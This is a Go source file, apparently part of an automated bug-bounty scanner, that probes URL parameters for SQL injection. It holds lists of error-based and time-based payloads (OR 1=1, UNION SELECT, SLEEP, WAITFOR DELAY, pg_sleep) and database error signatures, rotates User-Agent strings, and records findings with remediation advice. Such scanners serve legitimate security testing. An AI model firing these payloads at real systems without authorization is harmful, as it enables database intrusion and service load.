package vuln

import (
	"context"
	"fmt"
	"io"
	"net/http"
	"strings"
	"time"

	"github.com/farha/autobb/pkg/collector"
	"github.com/farha/autobb/pkg/model"
)

// SQLiChecker tests for SQL injection vulnerabilities.
type SQLiChecker struct {
	client *http.Client
}

// NewSQLiChecker creates a new SQLi checker.
func NewSQLiChecker() *SQLiChecker {
	return &SQLiChecker{
		client: &http.Client{
			Timeout: 30 * time.Second,
		},
	}
}

// TestErrorBased tests for error-based SQL injection.
func (s *SQLiChecker) TestErrorBased(ctx context.Context, baseURL string, params []string) []model.Finding {
	var findings []model.Finding

	errorPayloads := []string{
		"'", "\"", "`", "\\", ";", "'\"`",
		"' OR 1=1 --", "' OR '1'='1",
		"') OR 1=1 --", "' OR 1=1 #",
		"\" OR 1=1 --", "1' AND 1=1 --",
		"1' AND 1=2 --", "1' ORDER BY 1--",
		"1' ORDER BY 100--", "' UNION SELECT 1 --",
		"' UNION SELECT 1,2,3,4 --", "admin' --",
	}

	errorPatterns := []string{
		"sql", "mysql", "syntax error", "unclosed quotation",
		"odbc", "sqlite", "postgresql", "oracle", "microsoft",
		"driver", "db2", "sqlsrv", "mariadb", "database error",
		"you have an error in your sql", "warning: mysql",
		"supplied argument is not a valid mysql", "mysql_fetch",
		"division by zero", "pg_query", "SQLSTATE",
		"ORA-", "PLS-", "mssql", "sqlcmd",
		"unexpected end of SQL", "incorrect syntax",
		"quoted string not properly terminated",
		"mysql_num_rows", "num_rows", "unknown column",
		"where clause", "order by clause",
	}

	if len(params) == 0 {
		params = []string{"id", "page", "q", "user", "name", "category", "product", "order"}
	}

	for _, param := range params {
		for _, payload := range errorPayloads {
			select {
			case <-ctx.Done():
				return findings
			default:
			}

			finding := s.testErrorBased(ctx, baseURL, param, payload, errorPatterns)
			if finding != nil {
				findings = append(findings, *finding)
				break
			}
		}
	}

	return findings
}

func (s *SQLiChecker) testErrorBased(ctx context.Context, baseURL, param, payload string, errorPatterns []string) *model.Finding {
	testURL := buildTestURL(baseURL, param, payload)

	req, err := http.NewRequestWithContext(ctx, "GET", testURL, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("User-Agent", collector.GetRandomUserAgent())

	resp, err := s.client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()

	body, err := io.ReadAll(io.LimitReader(resp.Body, 100*1024))
	if err != nil {
		return nil
	}
	bodyStr := strings.ToLower(string(body))

	for _, pattern := range errorPatterns {
		if strings.Contains(bodyStr, strings.ToLower(pattern)) {
			finding := &model.Finding{
				ID:          fmt.Sprintf("SQLI-%d", time.Now().UnixNano()%100000),
				Title:       "SQL Injection (Error-Based)",
				Description: fmt.Sprintf("A SQL injection vulnerability was detected in "+
					"the '%s' parameter. Error-based injection confirmed via database "+
					"error messages in the response.", param),
				Severity:    model.SeverityCritical,
				Type:        model.VulnTypeSQLi,
				URL:         testURL,
				Parameter:   param,
				Payload:     payload,
				Evidence:    fmt.Sprintf("Error pattern matched: %s\nTest URL: %s", pattern, testURL),
				Remediation: "Use parameterized queries (prepared statements) instead of " +
					"string concatenation. Implement proper input validation and use " +
					"an ORM that handles parameterization automatically.",
				CWE:       89,
				CVSS:      9.8,
				Timestamp: time.Now(),
			}
			AddEducation(finding)
			finding.ComputeDedupHash()
			return finding
		}
	}

	return nil
}

// TestTimeBased tests for time-based blind SQL injection.
func (s *SQLiChecker) TestTimeBased(ctx context.Context, baseURL string, params []string, delaySeconds int) []model.Finding {
	var findings []model.Finding

	if delaySeconds < 2 {
		delaySeconds = 3
	}

	// Build time-based payloads for different DBMS
	timePayloads := []string{
		fmt.Sprintf("' OR SLEEP(%d) --", delaySeconds),
		fmt.Sprintf("' WAITFOR DELAY '0:0:%d' --", delaySeconds),
		fmt.Sprintf("1' AND SLEEP(%d) --", delaySeconds),
		fmt.Sprintf("1; SELECT SLEEP(%d) --", delaySeconds),
		fmt.Sprintf("' OR pg_sleep(%d) --", delaySeconds),
		fmt.Sprintf("' OR BENCHMARK(5000000,MD5('test')) --"),
	}

	if len(params) == 0 {
		params = []string{"id", "page", "q", "user", "name"}
	}

	for _, param := range params {
		for _, payload := range timePayloads {
			select {
			case <-ctx.Done():
				return findings
			default:
			}

			start := time.Now()
			testURL := buildTestURL(baseURL, param, payload)

			req, err := http.NewRequestWithContext(ctx, "GET", testURL, nil)
			if err != nil {
				continue
			}
			req.Header.Set("User-Agent", collector.GetRandomUserAgent())

			resp, err := s.client.Do(req)
			if err != nil {
				continue
			}
			resp.Body.Close()

			elapsed := time.Since(start)

			// If response took significantly longer than expected (>= delay)
			if elapsed >= time.Duration(delaySeconds)*time.Second {
				finding := &model.Finding{
					ID:          fmt.Sprintf("SQLI-T-%d", time.Now().UnixNano()%100000),
					Title:       "SQL Injection (Time-Based Blind)",
					Description: fmt.Sprintf("A time-based blind SQL injection vulnerability "+
						"was detected in the '%s' parameter. Response delay of %v "+
						"indicates successful injection.", param, elapsed),
					Severity:    model.SeverityCritical,
					Type:        model.VulnTypeSQLi,
					URL:         testURL,
					Parameter:   param,
					Payload:     payload,
					Evidence:    fmt.Sprintf("Response time: %v (expected >= %ds)", elapsed, delaySeconds),
					Remediation: "Use parameterized queries (prepared statements). " +
						"Implement input validation and sanitization.",
					CWE:       89,
					CVSS:      9.8,
					Timestamp: time.Now(),
				}
				AddEducation(finding)
				finding.ComputeDedupHash()
				findings = append(findings, *finding)
				break
			}
		}
	}

	return findings
}

// SQLiErrorPatterns returns database error patterns to detect SQLi.
func SQLiErrorPatterns() []string {
	return []string{
		"you have an error in your sql",
		"warning: mysql",
		"unclosed quotation mark",
		"sql syntax",
		"mysql_fetch",
		"mysql_num_rows",
		"pg_query",
		"sqlite",
		"sqlsrv",
		"odbc",
		"driver",
	}
}
